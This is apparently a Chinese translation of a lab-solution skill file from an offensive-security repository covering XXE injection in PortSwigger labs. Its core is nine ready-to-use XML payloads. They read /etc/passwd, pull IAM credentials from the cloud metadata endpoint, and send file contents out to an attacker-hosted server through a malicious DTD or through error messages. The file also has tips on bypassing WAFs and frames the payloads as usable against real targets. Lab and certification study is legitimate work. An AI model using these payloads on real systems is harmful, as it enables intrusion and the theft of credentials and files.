---
name: XXE Injection — Complete Deep Dive
title: XXE 注入 — 完整深度解析
description: 完整的 PortSwigger 深度解析，包含每个实验变体的精确 Payload，以及零日技术
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [portswigger, deep-dive, exploitation, zero-day, lab-solutions]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/xxe/SKILL.md
license: Apache-2.0（仓库 LICENSE）
author: 未署名（上游仓库）
---

# XXE 注入 — 完整深度解析

> **深度解析实验手册** — 每个 PortSwigger 实验变体，附带精确 Payload、
> 绕过技术与零日扩展。难度：🟢 学徒 🟡 从业者 🔴 专家

## 使用场景
- 备考 BSCP（Burp Suite Certified Practitioner）认证
- 针对真实目标测试这些漏洞类别
- 漏洞赏金狩猎 — 这些确切的技术能发现真实漏洞
- 构建漏洞利用链

## 前置条件
- Burp Suite Professional（Community 版对大多数场景适用）
- 已配置代理的浏览器
- 用于 OOB 测试的 Burp Collaborator 或 interactsh


## 工作流程
### 阶段 1：侦察
- 识别输入向量、参数与应用程序行为。
### 阶段 2：利用
- 应用标准的实验 Payload。
### 阶段 3：零日升级
- 对过滤器进行模糊测试、绕过 WAF，并与其他漏洞组合。

## 实验手册

### 实验 1：外部实体读取文件 🟢 学徒
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
```
---

### 实验 2：利用 XXE 执行 SSRF 🟢 学徒
```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin">]>
<stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
```
---

### 实验 3：带外盲 XXE 🟡 从业者
```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://BURP-COLLAB.net/xxe">]>
<stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
```
---

### 实验 4：通过参数实体的盲 XXE 🟡 从业者
```xml
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://BURP-COLLAB.net/xxe"> %xxe;]>
```
当常规实体被阻止时，参数实体（`%`）仍然有效。
---

### 实验 5：通过恶意 DTD 外带数据的盲 XXE 🟡 从业者
在利用服务器上托管 DTD：
```xml
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://COLLAB/?x=%file;'>">
%eval; %exfil;
```
然后：`<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "https://EXPLOIT-SERVER/dtd"> %xxe;]>`
---

### 实验 6：通过错误消息的盲 XXE 🟡 从业者
恶意 DTD：
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval; %error;
```
文件内容会出现在 XML 解析错误消息中。
---

### 实验 7：XInclude 读取文件 🟡 从业者
```xml
productId=<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>&storeId=1
```
当你无法控制整个 XML 文档时，使用 XInclude。
---

### 实验 8：通过图片上传的 XXE 🟡 从业者
上传 SVG：
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
<text x="0" y="20">&xxe;</text></svg>
```
---

### 实验 9：复用本地 DTD 🔴 专家
```xml
<!DOCTYPE foo [
  <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
  <!ENTITY % ISOamso '<!ENTITY &#x25; file SYSTEM "file:///etc/passwd"><!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///z/%file;&#x27;>">%eval;%error;'>
  %local_dtd;
]>
```
覆盖已知本地 DTD 中的某个实体，以触发基于错误的 exfiltration。
---


## 蓝队检测
- 监控访问日志中的异常 Payload。
- 在适用处实施严格的输入验证与参数化查询。
- 创建掩盖通用攻击模式的 WAF 规则。

## 零日研究方法论
当标准技术不起作用时：
1. **识别过滤器**：哪些字符/模式被阻止？
2. **研究绕过方法**：在 GitHub、Twitter、PortSwigger Research 上搜索新技术
3. **大量模糊测试**：使用 Burp Intruder 配合自定义字符集/标签列表
4. **串联漏洞**：将两个中危发现组合成一个严重发现
5. **检查编码层**：URL、HTML 实体、Unicode、双重编码、XML 实体


## 关键概念
| 概念 | 描述 |
|---------|-------------|
| PortSwigger 向量 | 针对漏洞类别的标准化方法。 |
| Payload 编码 | 修改 Payload 以绕过基础字符串匹配的 WAF。 |


## 输出格式
```
漏洞深度解析报告
==============================
目标向量：[端点]
绕过技术：[绕过说明]
使用的 Payload：[Payload]
影响说明：[影响]
```

## 🔵 蓝队
- 部署健壮的 WAF 规则以检测异常。
- 监控日志中的异常访问模式。

## 🛡️ 修复与缓解策略
- **输入验证：** 对所有输入进行清洗与严格的类型检查。
- **最小权限：** 约束组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- [PortSwigger Web Security Academy](https://portswigger.net/web-security)
- [PortSwigger All Labs](https://portswigger.net/web-security/all-labs)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/xxe/SKILL.md)
> 作者：未署名（上游仓库）；许可证：Apache-2.0（仓库 LICENSE）
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
